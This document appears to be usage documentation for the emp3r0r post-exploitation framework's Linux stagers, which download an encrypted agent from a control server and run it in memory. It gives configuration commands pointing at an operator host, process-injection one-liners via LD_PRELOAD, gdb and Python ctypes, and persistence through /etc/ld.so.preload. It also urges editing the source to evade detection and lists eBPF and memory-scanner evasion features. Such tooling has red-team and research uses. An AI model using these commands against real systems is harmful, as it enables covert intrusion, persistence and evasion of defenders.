# Linux Stager

emp3r0r provides two types of stagers for Linux: the standard `stager` module and the advanced `shellcode_stager` module.

> [!IMPORTANT]
> **Recommended Method**: `shellcode_stager` is the **highly recommended** way to run emp3r0r on Linux targets. It offers superior stealth by loading the agent entirely in shared memory, avoiding disk artifacts.
>
> **Operational Security (OpSec)**: Users are strongly advised to **modify the stager source code** (found in `core/modules/stager/` and `core/modules/shellcode_stager/`) before compilation. Customizing the code helps evade static detections and behavioral analysis.

## Standard Stager (`stager`)

The standard Linux stager is a small executable or shared library designed to download and execute the full emp3r0r agent payload. It supports AES encryption and compression to evade detection and ensure secure delivery.

### Features

- **Small Footprint**: Minimal code to download and execute the agent.
- **Encryption**: Uses AES-128-CTR to decrypt the payload.
- **Compression**: Supports DEFLATE compression to reduce payload size.
- **Flexible Delivery**: Downloads payload via HTTP.
- **Formats**: Can be built as an ELF executable or a Shared Object (`.so`).
- **Stealth**: The `.so` format is **highly recommended** for stealth. It can be loaded into existing processes or executed via `LD_PRELOAD`, making it significantly harder to detect compared to a standalone executable.

### Configuration

The stager is configured via the `stager` module in the emp3r0r console.

#### Options

| Option          | Description                                                             | Default |
| :-------------- | :---------------------------------------------------------------------- | :------ |
| `BUILD_EXE`     | Build as an executable (`yes`) or shared object (`no`).                 | `no`    |
| `ARCH`          | Target architecture (`amd64`, `386`, `arm`, `riscv64`).                 | `amd64` |
| `DOWNLOAD_HOST` | The emp3r0r listener that hosts the payload (or a reverse proxy to it). |         |
| `DOWNLOAD_PORT` | The port of the HTTP server.                                            | `8000`  |
| `DOWNLOAD_PATH` | The path to the payload on the server (e.g., `/agent`), HTTP only.      | `/`     |
| `DOWNLOAD_KEY`  | The AES key used to encrypt the payload.                                |         |
| `LISTENER_TYPE` | Listener protocol type: `HTTP`, `TCP`, or `UDP`.                        | `HTTP`  |

### Usage

1.  **Start the Listener**: Serve the encrypted agent payload with the emp3r0r listener (you can reverse proxy it, but the stager cannot pull from arbitrary servers).
2.  **Configure Stager**:
    ```bash
    stager --DOWNLOAD_HOST 192.168.1.100 --DOWNLOAD_PORT 8080 --DOWNLOAD_PATH /agent.enc --DOWNLOAD_KEY my_secret_key --BUILD_EXE no
    ```
    Build an agent payload for the same transport profile:
    ```bash
    generate --type linux_executable --arch amd64 --cc your.domain.com
    ```
    Optional: enable Conditional C2 in the generated runtime configuration with `PreflightURL`, `PreflightIntervalMin`, and `PreflightIntervalMax`.
3.  **Deploy**: Upload `stager.so` (preferred) or `stager` to the target.
4.  **Execute**:
    - **Shared Object (`.so`)**:
      - **LD_PRELOAD** (easiest):
        ```bash
        LD_PRELOAD=./stager.so ls
        ```
      - **GDB**: Inject into a running process (needs `ptrace`):
        ```bash
        gdb -n -q -batch -ex "attach <PID>" -ex "call dlopen(\"/path/to/stager.so\", 2)" -ex "detach" -ex "quit"
        ```
      - **Language runtimes**:
        ```bash
        python3 -c 'import ctypes; ctypes.CDLL("./stager.so")'
        ```
      - **Persistence**: Add to `/etc/ld.so.preload` (root) or patch a binary with `elf_patch`.
    - **Executable**: Run directly: `./stager`

With this flow, the stager decrypts in memory, launches the agent, and the agent can be gated by preflight policy (if configured), improving covertness.

## Shellcode Stager (`shellcode_stager`)

The `shellcode_stager` module is an advanced multi-stage stager that loads the agent payload directly from memory, similar to sRDI (Shellcode Reflective DLL Injection) on Windows. This technique avoids writing the agent binary to disk, significantly improving stealth.

### Features

- **3-Stage Architecture**: Refactored into a streamlined 3-stage process (stage0, stage1, stage2), drastically reducing the initial shellcode size for improved stealth and delivery success rates.
  - **Stage 0 (`stager.bin`)**: micro downloader (network + memory syscalls only).
  - **Stage 1 (`loader.bin`)**: reflective loader (AES + DEFLATE + ELF runtime logic).
- **eBPF Evasion**: Implements advanced indirect syscalls via vDSO gadget resolution, bypassing modern eBPF tracing.
- **XOR Encrypted Staged Blobs**: Payloads and delivery blobs are XOR encrypted in-transit.
- **In-Memory Loading**: Loads ELF binaries directly from memory (sRDI-like).
- **Encryption & Compression**: AES-CTR + DEFLATE are handled in Stage 1.
- **Multiple Protocols**: Supports HTTP, TCP, and UDP for payload delivery.
- **Shared Memory Execution**: Executes the agent in a shared memory space, allowing the stager to manage the agent's lifecycle (e.g., suspension and resumption).
- **Self-Suspension & Payload Rotation**: The agent can suspend itself and signal the stager to re-encrypt (rotate) the payload in memory with a new XOR key while idle, periodically rotating to evade memory scanners.
- **Library Stomping**: Can stomp (overwrite) existing system libraries in memory to host the agent/modules, restoring the original mappings when finished.

### Runtime Flow

1. Stage 0 connects to the listener and downloads a combined blob into a single executable `mmap` buffer.
2. Stage 0 jumps to the beginning of the blob and passes `(base_addr, total_size)` to Stage 1.
3. Stage 1 uses `STAGE1_SIZE` to locate appended payload bytes.
4. Stage 1 decrypts + inflates the payload in memory, then forks and reflectively runs the Go ELF.

### Configuration

Use the `shellcode_stager` module in the emp3r0r console.

#### Options

| Option          | Description                                        | Default |
| :-------------- | :------------------------------------------------- | :------ |
| `LISTENER_TYPE` | Listener protocol type: `HTTP`, `TCP`, or `UDP`.   | `HTTP`  |
| `DOWNLOAD_HOST` | The host to download the payload from.             |         |
| `DOWNLOAD_PORT` | The port to download the payload from.             | `8000`  |
| `DOWNLOAD_PATH` | The path to download the payload from (HTTP only). | `/`     |
| `DOWNLOAD_KEY`  | The key to decrypt the payload.                    |         |

### Usage

1.  **Start the Listener**: Ensure your listener serves `loader.bin + encrypted/compressed agent payload`.
2.  **Configure Stager**:
    ```bash
    shellcode_stager --LISTENER_TYPE HTTP --DOWNLOAD_HOST 192.168.1.100 --DOWNLOAD_PORT 8080 --DOWNLOAD_PATH /agent.enc --DOWNLOAD_KEY my_secret_key
    ```
3.  **Deploy**: The module will generate a shellcode payload that you can inject or execute on the target.

> [!NOTE]
> Build outputs for `shellcode_stager` now include both `stager.bin` (Stage 0) and `loader.bin` (Stage 1).

## Manual Compilation

You can also manually compile the stagers from source located in `core/modules/stager/` and `core/modules/shellcode_stager/`.

```bash
cd core/modules/stager
# Edit stager.c to set macros if needed, or pass them via make
make stager_so
```
